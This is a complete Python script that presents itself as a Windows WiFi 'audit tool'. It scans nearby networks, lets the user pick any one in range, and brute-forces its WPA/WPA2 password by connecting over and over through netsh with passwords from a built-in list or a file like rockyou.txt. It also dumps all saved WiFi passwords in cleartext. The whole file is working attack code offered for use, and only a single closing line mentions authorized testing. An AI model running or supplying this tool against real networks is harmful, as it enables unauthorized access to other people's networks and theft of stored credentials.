#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════╗
║      CODNOZ WiFi - Wireless Audit Tool           ║
║   Scan + Crack + Extract | By @ethicalcodnoz     ║
╚══════════════════════════════════════════════════╝
  Usage: python wifi_crack.py
  Requires: Administrator privileges
"""

import subprocess
import sys
import os
import io
import time
import re
from datetime import datetime

if sys.stdout.encoding != 'utf-8':
    sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8', errors='replace')

from rich.console import Console
from rich.panel import Panel
from rich.text import Text
from rich.table import Table
from rich.progress import Progress, SpinnerColumn, BarColumn, TextColumn, TimeElapsedColumn
from rich.prompt import Prompt, IntPrompt
from rich import box
from rich.rule import Rule

console = Console()

# ─────────────────────────────────────────────────
# BUILT-IN WORDLIST — common wifi passwords
# ─────────────────────────────────────────────────

BUILTIN_PASSWORDS = [
    "12345678", "123456789", "1234567890", "0123456789",
    "password", "password1", "password123", "password1234",
    "qwerty123", "qwertyui", "qwerty12", "qwertyuiop",
    "abcdefgh", "abcd1234", "abc12345", "abcdef123",
    "11111111", "12341234", "12121212", "00000000",
    "87654321", "98765432", "1q2w3e4r", "q1w2e3r4",
    "iloveyou", "trustno1", "sunshine", "princess1",
    "football", "baseball", "dragon12", "master12",
    "letmein1", "welcome1", "monkey12", "shadow12",
    "admin123", "admin1234", "root1234", "toor1234",
    "test1234", "guest1234", "user1234", "pass1234",
    "wifi1234", "wifipass", "internet", "wireless",
    "homewifi", "mywifi123", "wifipassword", "netgear1",
    "linksys1", "default1", "dlink123", "tplink123",
    "router123", "modem123", "broadband", "spectrum1",
    "comcast1", "xfinity1", "changeme", "P@ssw0rd",
    "asdfghjk", "zxcvbnm1", "samsung1", "iphone12",
    "android1", "windows1", "computer", "security",
    "access12", "connect1", "network1", "gateway1",
    "hotspot1", "mobile12", "pakistan1", "india123",
    "delhi123", "mumbai12", "london12", "newyork1",
    "batman12", "superman", "spiderman1", "ironman1",
    "cricket1", "sachin10", "virat123", "dhoni007",
    "rahul123", "amit1234", "kumar123", "singh123",
    "mohammad", "ali12345", "khan1234", "ahmed123",
    "love1234", "baby1234", "angel123", "honey123",
    "lucky123", "happy123", "sweet123", "cool1234",
    "king1234", "queen123", "prince12", "royal123",
    "hello123", "world123", "star1234", "moon1234",
    "fire1234", "water123", "power123", "super123",
    "turbo123", "speed123", "fast1234", "quick123",
    "black123", "white123", "gold1234", "diamond1",
    "money123", "dollar12", "business", "success1",
    "freedom1", "forever1", "friends1", "family12",
    "brother1", "school12", "college1", "student1",
    "teacher1", "engineer", "1234abcd", "abcd12345",
    "aaaaaaaa", "aaaaaa12", "zzzzzzzz", "99999999",
    "88888888", "77777777", "66666666", "55555555",
    "44444444", "33333333", "22222222", "qazwsx12",
    "zaq12wsx", "1234qwer", "qwer1234", "asdf1234",
    "1a2b3c4d", "a1b2c3d4", "pass@123", "test@123",
    "admin@123", "root@123", "welcome@1", "login123",
]

# ─────────────────────────────────────────────────
# XML TEMPLATE FOR WPA/WPA2 PROFILE
# ─────────────────────────────────────────────────

PROFILE_WPA2 = """<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
    <name>{ssid}</name>
    <SSIDConfig>
        <SSID>
            <name>{ssid}</name>
        </SSID>
    </SSIDConfig>
    <connectionType>ESS</connectionType>
    <connectionMode>manual</connectionMode>
    <MSM>
        <security>
            <authEncryption>
                <authentication>{auth}</authentication>
                <encryption>{enc}</encryption>
                <useOneX>false</useOneX>
            </authEncryption>
            <sharedKey>
                <keyType>passPhrase</keyType>
                <protected>false</protected>
                <keyMaterial>{key}</keyMaterial>
            </sharedKey>
        </security>
    </MSM>
</WLANProfile>"""

# ─────────────────────────────────────────────────
# BANNER
# ─────────────────────────────────────────────────

def print_banner():
    banner = Text()
    banner.append("""
  ██████╗ ██████╗ ██████╗ ███╗   ██╗ ██████╗ ███████╗
 ██╔════╝██╔═══██╗██╔══██╗████╗  ██║██╔═══██╗╚══███╔╝
 ██║     ██║   ██║██║  ██║██╔██╗ ██║██║   ██║  ███╔╝ 
 ██║     ██║   ██║██║  ██║██║╚██╗██║██║   ██║ ███╔╝  
 ╚██████╗╚██████╔╝██████╔╝██║ ╚████║╚██████╔╝███████╗
  ╚═════╝ ╚═════╝ ╚═════╝ ╚═╝  ╚═══╝ ╚═════╝ ╚══════╝
    """, style="bold cyan")
    banner.append("      C O D N O Z   W i F i   v1.0\n", style="bold white")
    banner.append("    Scan  ·  Attack  ·  Crack  ·  Dump\n", style="dim cyan")
    banner.append("          By @ethicalcodnoz\n", style="bold yellow")
    console.print(Panel(banner, border_style="cyan", padding=(0, 4)))
    console.print(f"  [dim]{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}[/dim]\n")

# ─────────────────────────────────────────────────
# HELPERS
# ─────────────────────────────────────────────────

def run_cmd(args: list[str], timeout: int = 10) -> str:
    try:
        r = subprocess.run(args, capture_output=True, text=True,
                           timeout=timeout, encoding='utf-8', errors='replace')
        return r.stdout
    except:
        return ""

def is_admin() -> bool:
    try:
        return subprocess.run(["net", "session"], capture_output=True, timeout=5).returncode == 0
    except:
        return False

def map_auth(auth_str: str) -> tuple[str, str]:
    a = auth_str.upper()
    if "WPA3" in a:       return "WPA3SAE", "AES"
    if "WPA2" in a:       return "WPA2PSK", "AES"
    if "WPA" in a:        return "WPAPSK",  "TKIP"
    if "WEP" in a:        return "open",    "WEP"
    return "WPA2PSK", "AES"

def disconnect():
    subprocess.run(["netsh", "wlan", "disconnect"],
                   capture_output=True, timeout=5)

def delete_profile(ssid: str):
    subprocess.run(["netsh", "wlan", "delete", "profile", f"name={ssid}"],
                   capture_output=True, timeout=5)

def is_connected_to(ssid: str) -> bool:
    out = run_cmd(["netsh", "wlan", "show", "interfaces"])
    state = re.search(r"State\s*:\s*(.+)", out)
    name  = re.search(r"(?<!\bB)SSID\s*:\s*(.+)", out)
    if state and name:
        return "connected" in state.group(1).strip().lower() and name.group(1).strip() == ssid
    return False

# ─────────────────────────────────────────────────
# PHASE 1 — SCAN ALL NEARBY NETWORKS
# ─────────────────────────────────────────────────

def scan_all() -> list[dict]:
    console.print(Rule("[bold cyan][ PHASE 1 — SCANNING ALL NETWORKS IN RANGE ][/bold cyan]", style="cyan"))

    with Progress(SpinnerColumn(style="cyan"), TextColumn("[cyan]Scanning wireless spectrum..."),
                  console=console) as p:
        p.add_task("scan")
        out = run_cmd(["netsh", "wlan", "show", "networks", "mode=bssid"], timeout=15)
        time.sleep(1)

    nets = []
    cur = {}
    for line in out.split('\n'):
        line = line.strip()
        if line.startswith("SSID") and "BSSID" not in line:
            if cur.get("ssid"):
                nets.append(cur)
            cur = {"ssid": line.split(":", 1)[1].strip() if ":" in line else "",
                   "bssid": "", "signal": "0%", "auth": "", "cipher": "", "channel": ""}
        elif "BSSID" in line and ":" in line:
            cur["bssid"] = line.split(":", 1)[1].strip()
        elif "Signal" in line:
            cur["signal"] = line.split(":", 1)[1].strip()
        elif "Authentication" in line:
            cur["auth"] = line.split(":", 1)[1].strip()
        elif "Encryption" in line:
            cur["cipher"] = line.split(":", 1)[1].strip()
        elif "Channel" in line and not cur.get("channel_set"):
            cur["channel"] = line.split(":", 1)[1].strip()
            cur["channel_set"] = True
    if cur.get("ssid"):
        nets.append(cur)

    # Dedup by SSID, keep strongest signal
    seen = {}
    for n in nets:
        s = n["ssid"]
        if not s:
            continue
        sig = int(n["signal"].replace('%', '')) if n["signal"].replace('%', '').isdigit() else 0
        if s not in seen or sig > int(seen[s]["signal"].replace('%', '')):
            seen[s] = n
    unique = list(seen.values())

    console.print()
    table = Table(title=f"[bold cyan]All Networks in Range  —  {len(unique)} found[/bold cyan]",
                  box=box.HEAVY_EDGE, border_style="cyan", header_style="bold bright_cyan")
    table.add_column("#", style="bold white", justify="right", width=4)
    table.add_column("SSID", style="bold green", width=26)
    table.add_column("BSSID", style="dim", width=20)
    table.add_column("CH", justify="center", width=4)
    table.add_column("SIGNAL", width=18)
    table.add_column("SECURITY", style="yellow", width=20)

    for i, n in enumerate(unique, 1):
        sig = int(n["signal"].replace('%', '')) if n["signal"].replace('%', '').isdigit() else 0
        color = "green" if sig > 60 else "yellow" if sig > 30 else "red"
        bars = "█" * (sig // 10) + "░" * (10 - sig // 10)
        lock = "🔓" if "Open" in n["auth"] else "🔒"
        table.add_row(str(i), n["ssid"], n["bssid"], n["channel"],
                      f"[{color}]{bars} {n['signal']}[/{color}]",
                      f"{lock} {n['auth']}")

    console.print(table)
    console.print()
    return unique

# ─────────────────────────────────────────────────
# PHASE 2 — BRUTE FORCE ANY NETWORK
# ─────────────────────────────────────────────────

def attack(target: dict, passwords: list[str]) -> str | None:
    ssid = target["ssid"]
    auth_xml, enc_xml = map_auth(target["auth"])

    console.print(Rule("[bold red][ PHASE 2 — BRUTE FORCE ATTACK ][/bold red]", style="red"))

    info = Table(box=box.SIMPLE, show_header=False, border_style="dim red", padding=(0, 2))
    info.add_column(width=12); info.add_column()
    info.add_row("[bold]Target", f"[bold cyan]{ssid}[/bold cyan]")
    info.add_row("[bold]BSSID", f"[dim]{target['bssid']}[/dim]")
    info.add_row("[bold]Security", f"[yellow]{target['auth']}[/yellow]  →  {auth_xml}/{enc_xml}")
    info.add_row("[bold]Signal", target["signal"])
    info.add_row("[bold]Wordlist", f"[white]{len(passwords)} passwords[/white]")
    console.print(info)
    console.print()

    temp_xml = os.path.join(os.environ.get("TEMP", "."), "_codnoz_tmp.xml")

    # Disconnect from current network first
    disconnect()
    time.sleep(1)

    cracked_pw = None

    with Progress(
        SpinnerColumn(spinner_name="dots", style="red"),
        TextColumn("[progress.description]{task.description}", justify="left"),
        BarColumn(bar_width=30, style="red", complete_style="bright_green"),
        TextColumn("[bold]{task.completed}/{task.total}[/bold]"),
        TimeElapsedColumn(),
        console=console, expand=False,
    ) as prog:
        task = prog.add_task("Attacking...", total=len(passwords))

        for idx, pwd in enumerate(passwords):
            short = pwd[:18] + ".." if len(pwd) > 18 else pwd
            prog.update(task, description=f"[red]►[/red] [dim]{short.ljust(20)}[/dim]")

            # Write temp profile
            xml = PROFILE_WPA2.format(ssid=ssid, auth=auth_xml, enc=enc_xml, key=pwd)
            try:
                with open(temp_xml, 'w', encoding='utf-8') as f:
                    f.write(xml)
            except:
                prog.advance(task)
                continue

            # Clean slate
            delete_profile(ssid)
            time.sleep(0.3)

            # Add profile
            add_out = run_cmd(["netsh", "wlan", "add", "profile", f"filename={temp_xml}"], timeout=5)
            if "added" not in add_out.lower() and "is added" not in add_out.lower():
                prog.advance(task)
                continue

            # Attempt connection
            run_cmd(["netsh", "wlan", "connect", f"name={ssid}"], timeout=5)

            # Wait for handshake — 2.5s is enough for most routers to accept/reject
            time.sleep(2.5)

            if is_connected_to(ssid):
                cracked_pw = pwd
                prog.update(task, completed=len(passwords),
                            description=f"[bold green]★ CRACKED[/bold green]  [bold]{pwd}[/bold]")
                break

            # Failed — disconnect, next password
            disconnect()
            time.sleep(0.5)
            prog.advance(task)

    # Cleanup
    try: os.remove(temp_xml)
    except: pass
    if not cracked_pw:
        delete_profile(ssid)

    console.print()

    if cracked_pw:
        result = Text()
        result.append("\n     ★  PASSWORD CRACKED  ★\n\n", style="bold bright_green")
        result.append(f"     Network :  {ssid}\n", style="bold cyan")
        result.append(f"     Password:  {cracked_pw}\n", style="bold bright_red")
        result.append(f"     Auth    :  {target['auth']}\n", style="yellow")
        result.append(f"     Attempt :  #{idx+1} / {len(passwords)}\n", style="dim")
        result.append(f"     Status  :  CONNECTED ●\n", style="bold green")
        console.print(Panel(result, border_style="green",
                            title="[bold green]ACCESS GRANTED[/bold green]", padding=(0, 2)))
    else:
        console.print(Panel(
            f"  [bold red]✗  Exhausted {len(passwords)} passwords — no match.[/bold red]\n"
            "  [dim]Use a bigger wordlist (rockyou.txt) or targeted passwords for this network.[/dim]",
            border_style="red", title="[bold red]FAILED[/bold red]"))

    console.print()
    return cracked_pw

# ─────────────────────────────────────────────────
# PHASE 3 — DUMP ALL SAVED PASSWORDS (BONUS)
# ─────────────────────────────────────────────────

def dump_saved():
    console.print(Rule("[bold cyan][ BONUS — DUMP SAVED CREDENTIALS ][/bold cyan]", style="cyan"))
    out = run_cmd(["netsh", "wlan", "show", "profiles"])
    profiles = re.findall(r"All User Profile\s*:\s*(.+)", out)
    profiles = [p.strip() for p in profiles if p.strip()]

    if not profiles:
        console.print("  [dim]No saved profiles.[/dim]\n")
        return

    table = Table(title=f"[bold cyan]Saved Credentials ({len(profiles)} profiles)[/bold cyan]",
                  box=box.HEAVY_EDGE, border_style="cyan", header_style="bold bright_cyan")
    table.add_column("NETWORK", style="bold green", width=26)
    table.add_column("AUTH", style="yellow", width=18)
    table.add_column("PASSWORD", style="bold bright_red", width=26)
    table.add_column("", width=10)

    for prof in profiles:
        detail = run_cmd(["netsh", "wlan", "show", "profile", f"name={prof}", "key=clear"])
        pw = re.search(r"Key Content\s*:\s*(.+)", detail)
        au = re.search(r"Authentication\s*:\s*(.+)", detail)
        pwd = pw.group(1).strip() if pw else ""
        auth = au.group(1).strip() if au else "—"
        status = "[green]● FOUND[/green]" if pwd else "[dim]● NONE[/dim]"
        table.add_row(prof, auth, pwd if pwd else "[dim]—[/dim]", status)

    console.print(table)
    console.print()

# ─────────────────────────────────────────────────
# LOAD WORDLIST
# ─────────────────────────────────────────────────

def load_wordlist() -> list[str]:
    console.print("  [bold white]Wordlist options:[/bold white]")
    console.print("  [bold cyan]1.[/bold cyan]  Built-in  (160 common WiFi passwords)")
    console.print("  [bold cyan]2.[/bold cyan]  Custom file  (rockyou.txt, custom list, etc.)\n")

    choice = Prompt.ask("  [cyan]Select[/cyan]", choices=["1", "2"], default="1")

    if choice == "1":
        passwords = [p for p in BUILTIN_PASSWORDS if len(p) >= 8]
        console.print(f"  [dim]Loaded {len(passwords)} built-in passwords.[/dim]\n")
        return passwords
    else:
        path = Prompt.ask("  [cyan]Full path to wordlist file[/cyan]")
        try:
            with open(path, 'r', encoding='utf-8', errors='ignore') as f:
                passwords = [line.strip() for line in f if len(line.strip()) >= 8]
            console.print(f"  [dim]Loaded {len(passwords)} passwords from {os.path.basename(path)}[/dim]\n")
            return passwords
        except FileNotFoundError:
            console.print(f"  [red]File not found: {path}[/red]\n")
            return []

# ─────────────────────────────────────────────────
# MAIN
# ─────────────────────────────────────────────────

def main():
    print_banner()

    if not is_admin():
        console.print("  [bold red]✗  Run as Administrator.[/bold red]")
        console.print("  [dim]Right-click terminal → Run as Administrator[/dim]\n")
        sys.exit(1)
    console.print("  [bold green]✓[/bold green]  [dim]Administrator[/dim]\n")

    while True:
        console.print(Rule("[bold cyan][ MENU ][/bold cyan]", style="cyan"))
        console.print("  [bold cyan]1.[/bold cyan]  Scan All Nearby Networks")
        console.print("  [bold cyan]2.[/bold cyan]  Scan + Attack a Network")
        console.print("  [bold cyan]3.[/bold cyan]  Dump Saved WiFi Passwords")
        console.print("  [bold cyan]0.[/bold cyan]  Exit\n")

        pick = Prompt.ask("  [cyan]»[/cyan]", choices=["0","1","2","3"], default="2")

        if pick == "0":
            console.print("\n  [dim]@ethicalcodnoz — out.[/dim]\n")
            break

        elif pick == "1":
            scan_all()

        elif pick == "2":
            # 1) Scan everything in range
            networks = scan_all()
            if not networks:
                console.print("  [red]No networks detected. Check WiFi adapter.[/red]\n")
                continue

            # 2) Pick target — ANY network, not just saved ones
            idx = IntPrompt.ask(
                f"  [bold cyan]Pick target (1-{len(networks)})[/bold cyan]", default=1
            )
            if idx < 1 or idx > len(networks):
                console.print("  [red]Invalid.[/red]\n")
                continue

            target = networks[idx - 1]

            if "Open" in target["auth"]:
                console.print(f"  [green]{target['ssid']} is an open network — no password needed.[/green]\n")
                continue

            # 3) Load wordlist
            passwords = load_wordlist()
            if not passwords:
                continue

            # 4) Attack
            attack(target, passwords)

        elif pick == "3":
            dump_saved()

    console.print(Rule(style="dim cyan"))
    console.print("  [bold yellow]@ethicalcodnoz[/bold yellow]  [dim]| authorized testing only[/dim]\n")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        console.print("\n\n  [red]✗ Interrupted.[/red]\n")
        disconnect()
        sys.exit(0)
